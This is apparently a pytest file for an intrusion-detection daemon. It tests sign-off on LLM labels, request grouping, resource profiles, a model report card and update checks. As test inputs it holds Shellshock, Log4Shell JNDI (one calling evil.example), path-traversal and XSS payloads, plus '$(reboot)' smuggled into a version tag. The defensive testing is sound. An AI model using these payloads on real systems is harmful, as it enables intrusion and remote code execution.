"""LLM label sign-off, grouped reviews, model report card, resource profile, readiness summary, update check."""
import json
import time

import pytest

from port_authority.config import Config, ConfigError, LLMConfig, UpdatesConfig
from port_authority.engine.train import load_jsonl
from port_authority.feedback import FeedbackStore
from port_authority.llm.reviewer import fingerprint
from port_authority.profile import apply_profile, choose
from port_authority.updates import UpdateChecker, parse_version

from .test_llm import MALICIOUS, drain, make_reviewer


# ---------------------------------------------------------------- 1. sign-off for LLM "benign" labels
def test_llm_benign_labels_wait_for_an_admin(tmp_path):
    fb = FeedbackStore(str(tmp_path))
    fb.add_sample("GET /a", 0, source="llm")
    fb.add_sample("GET /b", 0, source="llm")
    fb.add_sample("GET /evil", 1, source="llm")       # malicious labels are not held back
    fb.add_sample("GET /ok", 0, source="admin")       # nor are an admin's own
    counts = fb.sample_counts()
    assert counts["pending_review"] == 2 and counts["benign"] == 1 and counts["malicious"] == 1
    texts, labels = load_jsonl(fb.samples_path)[:2]
    assert "GET /a" not in texts and "GET /b" not in texts and len(texts) == 2

    pending = fb.pending_samples()
    assert [p["text"] for p in pending] == ["GET /a", "GET /b"] and all(p["id"] for p in pending)
    assert fb.review_samples([pending[0]["id"]], approve=True, by="alice") == {"approved": 1, "still_pending": 1}
    assert "GET /a" in load_jsonl(fb.samples_path)[0]
    assert fb.review_samples(["all"], approve=False) == {"rejected": 1, "still_pending": 0}
    rows = [json.loads(line) for line in open(fb.samples_path)]
    assert [r["text"] for r in rows] == ["GET /a", "GET /evil", "GET /ok"] and rows[0]["approved_by"] == "alice"
    assert fb.review_samples(["nope"], approve=True) == {"approved": 0, "still_pending": 0}


def test_sign_off_can_be_turned_off(tmp_path):
    fb = FeedbackStore(str(tmp_path))
    fb.llm_benign_pending = False
    fb.add_sample("GET /a", 0, source="llm")
    assert fb.sample_counts()["pending_review"] == 0 and fb.sample_counts()["benign"] == 1


# ---------------------------------------------------------------- 3. one review per group
REQ = "GET /wp-login.php?id={n} HTTP/1.1\nHost: {host}\nUser-Agent: {ua}\nCookie: {cookie}\n\n"


def test_similar_requests_share_a_group():
    a = fingerprint(80, REQ.format(n=1, host="a.example", ua="Mozilla/5.0 (X11)", cookie="sid=abc"), ["rule PA-1 x (60)"])
    b = fingerprint(80, REQ.format(n=977, host="b.example", ua="curl/8.5.0", cookie="sid=zzz; t=1"), ["rule PA-1 x (60)"])
    assert a == b
    # different detections, port or path: separate reviews
    assert a != fingerprint(80, REQ.format(n=1, host="a.example", ua="curl/8", cookie="x=1"), ["rule PA-2 y (60)"])
    assert a != fingerprint(8080, REQ.format(n=1, host="a.example", ua="curl/8", cookie="x=1"), ["rule PA-1 x (60)"])
    assert a != fingerprint(80, REQ.format(n=1, host="a", ua="c", cookie="x=1").replace("wp-login", "xmlrpc"),
                            ["rule PA-1 x (60)"])


@pytest.mark.parametrize("header, value", [
    ("User-Agent", "() { :; }; /bin/cat /etc/passwd"),
    ("User-Agent", "${jndi:ldap://x/a}"),
    ("Cookie", "file=../../etc/passwd"),
    ("Referer", "http://x/<script>alert(1)</script>"),
    ("X-Api-Version", "anything-not-volatile"),
])
def test_attack_in_a_header_is_never_grouped_with_plain_requests(header, value):
    plain = "GET / HTTP/1.1\nHost: a.example\nUser-Agent: Mozilla/5.0\nCookie: sid=abc\n\n"
    lines = [ln for ln in plain.strip().split("\n") if not ln.startswith(header + ":")] + [f"{header}: {value}"]
    assert fingerprint(80, plain, ["model 0.8"]) != fingerprint(80, "\n".join(lines) + "\n\n", ["model 0.8"])


def test_followers_get_the_verdict_without_a_second_call_or_alert():
    from port_authority.engine.pipeline import Observation
    reviewer, provider, lists, store = make_reviewer(MALICIOUS, auto_block=True)
    alerts = []

    class Bus:
        def publish(self, topic, payload):
            alerts.append(topic)
    reviewer.bus = Bus()
    ids = []
    for i, ip in enumerate(["203.0.113.5", "203.0.113.6", "203.0.113.7"]):
        eid = store.add_event(ts=time.time(), sensor="nfqueue", src_ip=ip, score=60, action="flagged", reasons=["r"])
        ids.append(eid)
        assert reviewer.submit(event_id=eid, obs=Observation(sensor="nfqueue", src_ip=ip, dst_port=80), score=60,
                               reasons=["rule PA-1 x (60)"],
                               excerpt=REQ.format(n=i, host="h", ua=f"bot/{i}", cookie="a=b"))
    drain(reviewer)
    assert provider.calls == 1 and reviewer.stats["grouped"] == 2
    assert all(store.get_event(e)["llm_verdict"] == "malicious" for e in ids)
    assert all(lists.is_banned(ip) for ip in ("203.0.113.5", "203.0.113.6", "203.0.113.7"))
    assert alerts.count("alert") == 1  # one alert for the group, not three


# ---------------------------------------------------------------- 4. resource profile
def test_profile_choice():
    assert choose("auto", 512, 1) == "lite" and choose("auto", 1024, 4) == "lite"
    assert choose("auto", 2000, 1) == "lite" and choose("auto", 2000, 2) == "full"
    assert choose("auto", 8000, 1) == "full" and choose("auto", None, 1) == "full"
    assert choose("full", 256, 1) == "full" and choose("lite", 64000, 32) == "lite"


def test_lite_profile_only_touches_defaults():
    cfg = Config()
    cfg.memory.interval = 45           # the admin chose this: leave it alone
    info = apply_profile(cfg, ram_mb=512, cpus=1)
    assert info["profile"] == "lite" and cfg.memory.interval == 45
    assert cfg.fim.realtime is False and cfg.memory.max_processes == 100 and cfg.engine.model_max_chars == 512
    assert cfg.engine.model_enabled is True and len(info["changes"]) == 6
    full = Config()
    assert apply_profile(full, ram_mb=16000, cpus=8)["changes"] == [] and full.fim.realtime == Config().fim.realtime
    with pytest.raises(ConfigError):
        Config(general={"profile": "tiny"})


def test_lite_profile_warns_about_heavy_choices():
    cfg = Config()
    cfg.crs.enabled = True
    cfg.llm = LLMConfig(enabled=True, provider="ollama")
    notes = " ".join(apply_profile(cfg, ram_mb=900, cpus=1)["notes"])
    assert "CRS" in notes and "ollama" in notes


# ---------------------------------------------------------------- update check
class Res:
    def __init__(self, body):
        self.body = body


def checker(body, current="0.1.0", **cfg):
    alerts = []
    cfg = UpdatesConfig(**{"enabled": True, "repo": "acme/port-authority", **cfg})
    calls = []

    def fetch(url, headers, timeout):
        calls.append(url)
        if isinstance(body, Exception):
            raise body
        return Res(body)
    return UpdateChecker(lambda: cfg, fetch=fetch, publish=lambda t, p: alerts.append(p), current=current), alerts, calls


def test_versions():
    assert parse_version("v0.10.2") > parse_version("0.9.9") and parse_version("1.0") > parse_version("0.99.99")
    assert parse_version("nightly") == () and parse_version("v1.2.3-rc1") == (1, 2, 3)


def test_update_is_announced_once_and_nothing_is_installed():
    c, alerts, calls = checker(json.dumps({"tag_name": "v0.2.0", "html_url": "https://github.com/acme/port-authority/r"}))
    st = c.check()
    assert st["update_available"] and st["latest"] == "v0.2.0"
    assert calls == ["https://api.github.com/repos/acme/port-authority/releases/latest"]
    c.check()
    assert len(alerts) == 1 and alerts[0]["kind"] == "update" and "docs/updates.md" in alerts[0]["body"]


def test_no_update_and_bad_answers():
    c, alerts, _ = checker(json.dumps({"tag_name": "v0.1.0"}))
    assert not c.check()["update_available"] and alerts == []
    c, alerts, _ = checker(json.dumps({"tag_name": "$(reboot)"}))
    assert "unexpected version" in c.check()["error"] and alerts == []
    c, alerts, _ = checker("<html>rate limited</html>")
    assert "could not check" in c.check()["error"] and alerts == []


def test_updates_config():
    assert UpdatesConfig().enabled is True and UpdatesConfig().auto_install is True
    for bad in ({"enabled": True, "repo": ""}, {"repo": "no-slash"}, {"repo": "a/b/../c"}, {"repo": "a/b", "interval": "5m"}):
        with pytest.raises(ConfigError):
            UpdatesConfig(**bad)


# ---------------------------------------------------------------- through the daemon
from .conftest import FakeRunner, http  # noqa: E402
from .test_automode import USERS  # noqa: E402


@pytest.fixture
def daemon(tmp_path):
    from port_authority.daemon import Daemon
    cfg = tmp_path / "config.toml"
    cfg.write_text(f"""
[general]
state_dir = "{tmp_path / 'state'}"
mode = "monitor"
[engine]
custom_rules_dir = ""
""")
    d = Daemon(str(cfg), str(tmp_path / "secrets.toml"), socket_path=str(tmp_path / "pa.sock"), runner=FakeRunner(),
               require_root=False, enable_sensors=False, enable_network=False,
               group_lookup=lambda u, g: USERS.get(u, ("x", [])))
    d.setup()
    d.cfg_path = cfg
    yield d
    d.shutdown()


def call(d, uid, cmd, **args):
    return d.dispatch(d.authorizer.identify(uid, uid), cmd, args)


ATTACK = http("GET /?x=${jndi:ldap://evil.example/a} HTTP/1.1")
PLAIN = http("GET /index.html HTTP/1.1")


def test_model_report_card(daemon):
    r = call(daemon, 1001, "model.report")["result"]
    assert r["verdict"] == "not enough data" and r["reviewed"] == 0
    for i in range(15):
        eid = daemon.store.add_event(ts=time.time(), sensor="nfqueue", src_ip="203.0.113.9", score=98, action="flagged",
                                     reasons=["r"], excerpt=ATTACK.replace("/a}", f"/{i}}}"))
        daemon.store.set_label(eid, "tp")
    for i in range(6):
        eid = daemon.store.add_event(ts=time.time(), sensor="nfqueue", src_ip="203.0.113.9", score=60, action="flagged",
                                     reasons=["r"], excerpt=PLAIN.replace("index", f"page{i}"))
        daemon.store.set_label(eid, "fp")
    r = call(daemon, 1001, "model.report")["result"]
    assert r["reviewed"] == 21 and r["confirmed_attacks"]["n"] == 15 and r["false_positives"]["n"] == 6
    assert r["confirmed_attacks"]["rules"] == 15 and r["false_positives"]["rules"] == 0
    assert r["verdict"] in ("helping", "needs retraining") and 0 <= r["catch_rate"] <= 1
    assert r["verdict"] == ("helping" if r["catch_rate"] >= 0.7 and r["false_alarm_rate"] <= 0.3 else "needs retraining")
    from port_authority.cli_protect import render_model_report
    assert "attacks you confirmed (15)" in render_model_report(r)


def test_feedback_review_needs_admin(daemon):
    daemon.feedback.add_sample("GET /maybe", 0, source="llm")
    rows = call(daemon, 1001, "feedback.pending")["result"]
    assert len(rows) == 1
    assert not call(daemon, 1001, "feedback.review", ids=[rows[0]["id"]], approve=True)["ok"]
    assert not call(daemon, 1000, "feedback.review", ids="all", approve=True)["ok"]
    assert call(daemon, 1000, "feedback.review", ids=["all"], approve=True)["result"] == {"approved": 1,
                                                                                          "still_pending": 0}
    # the switch follows a config reload
    daemon.cfg_path.write_text(daemon.cfg_path.read_text() + "[feedback]\nllm_benign_needs_review = false\n")
    assert call(daemon, 1000, "config.reload")["ok"] and daemon.feedback.llm_benign_pending is False


def test_readiness_summary_falls_back_without_an_llm(daemon):
    r = call(daemon, 1001, "mode.readiness", explain=True)["result"]
    assert "summary" not in r and "no LLM" in r["summary_error"] and r["verdict"]
    assert "summary_error" not in call(daemon, 1001, "mode.readiness")["result"]


def test_readiness_summary_sends_counts_not_payloads(daemon):
    seen = {}

    class Gateway:
        def complete(self, purpose, system, user, **kw):
            seen.update(purpose=purpose, user=user)
            return type("R", (), {"text": " Mostly Log4Shell probes. "})()
    daemon.cfg.llm.enabled = True
    daemon.llm_gateway = Gateway()
    daemon.store.add_event(ts=time.time(), sensor="nfqueue", src_ip="203.0.113.44", score=98, action="would-block",
                           reasons=["rule PA-5001 Log4Shell JNDI lookup (98)"], excerpt=ATTACK)
    r = call(daemon, 1001, "mode.readiness", explain=True)["result"]
    assert r["summary"] == "Mostly Log4Shell probes." and seen["purpose"] == "ask"
    assert "203.0.113.44" not in seen["user"] and "jndi:ldap" not in seen["user"]

    def boom(*a, **k):
        raise RuntimeError("daily budget used up")
    daemon.llm_gateway.complete = boom
    r = call(daemon, 1001, "mode.readiness", explain=True)["result"]
    assert "budget" in r["summary_error"] and r["verdict"]


def test_status_shows_profile_and_update(daemon):
    daemon.cfg.updates = UpdatesConfig(enabled=False)
    st = call(daemon, 1001, "status")["result"]["protect"]
    assert st["profile"]["profile"] in ("full", "lite") and st["update"] is None
    assert call(daemon, 1001, "update.status")["result"]["enabled"] is False
    assert not call(daemon, 1001, "update.check")["ok"]
    from port_authority.cli_protect import render_profile, render_update
    assert "profile:" in render_profile(call(daemon, 1001, "status")["result"])
    assert "update checks are off" in render_update(call(daemon, 1001, "update.status")["result"])
